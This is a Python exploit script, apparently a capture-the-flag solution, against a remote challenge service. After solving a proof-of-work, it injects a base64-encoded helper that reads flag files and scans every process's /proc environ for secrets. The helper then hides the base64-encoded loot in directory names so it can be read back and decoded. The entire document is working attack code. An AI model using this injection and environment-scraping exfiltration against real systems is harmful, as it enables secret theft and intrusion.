#!/usr/bin/env python3
import socket, subprocess, sys, time, re, base64

HOST, PORT = "challs.glacierctf.com", 13377

def recv_until(s, token, timeout=25):
    s.settimeout(timeout); buf = b""
    while token not in buf:
        try: d = s.recv(4096)
        except socket.timeout: break
        if not d: break
        buf += d
    return buf

def solve_pow(s):
    buf = recv_until(s, b"Solution? ")
    m = re.search(rb"s\.[A-Za-z0-9+/=._-]+", buf)
    out = subprocess.check_output(["python3", "kctf-pow.py", "solve", m.group(0).decode()])
    s.sendall(out.decode().strip().splitlines()[-1].strip().encode() + b"\n")

helper = r'''
import os, glob, base64
parts = []
try:
    d = b"".join(open(f,"rb").read() for f in sorted(glob.glob("/tmp/prize_slices/*")))
    parts.append(b"PRIZE="+d)
except Exception as e:
    parts.append(b"PRIZE_ERR="+str(e).encode())
for p in ["/flag.txt","/flag","/app/flag.txt","/jail/flag.txt"]:
    try:
        parts.append(b"FILE"+p.encode()+b"="+open(p,"rb").read())
    except Exception:
        pass
for f in sorted(glob.glob("/proc/[0-9]*/environ")):
    try:
        e = open(f,"rb").read()
    except Exception:
        continue
    for kv in e.split(b"\x00"):
        if kv.startswith(b"FLAG="):
            parts.append(b"ENV"+f.encode()+b"="+kv)
blob = b"|".join(parts)
s = base64.urlsafe_b64encode(blob).decode()
os.makedirs("/boxes/box_01", exist_ok=True)
for i in range(0, max(len(s),1), 180):
    n = "/boxes/box_01/x%02d_%s" % (i//180, s[i:i+180])
    try:
        os.mkdir(n); os.chmod(n, 0)
    except Exception:
        pass
open("/tmp/exfil_done","w").write(s)
'''

b64h = base64.b64encode(helper.encode()).decode()
setup = "python3 -c \"import base64;open('/tmp/h.py','wb').write(base64.b64decode('%s'))\"\n" % b64h

s = socket.create_connection((HOST, PORT))
solve_pow(s)
recv_until(s, b"GO!", timeout=15)
s.sendall((setup + "python3 /tmp/h.py\n").encode())

log = b""
for i in range(6):
    log += recv_until(s, b"What is your guess? ", timeout=30)
    s.sendall(b"1\n")
end = time.time() + 8
s.settimeout(3)
while time.time() < end:
    try:
        d = s.recv(8192)
        if not d: log += b"<<EOF>>"; break
        log += d
    except socket.timeout: pass
s.close()

txt = log.decode(errors="replace")
open("exfil_raw.txt", "w").write(txt)
chunks = {}
for m in re.finditer(r"/boxes/box_01/x(\d{2})_([A-Za-z0-9_\-]+)", txt):
    chunks[int(m.group(1))] = m.group(2)
print("chunks:", sorted(chunks.keys()))
joined = "".join(chunks[i] for i in sorted(chunks))
# names may be padded with quotes; try decode
try:
    blob = base64.urlsafe_b64decode(joined + "=" * (-len(joined) % 4))
    print("=== EXFIL BLOB ===")
    print(blob.decode(errors="replace"))
except Exception as e:
    print("decode err", e)
    print(joined[:400])
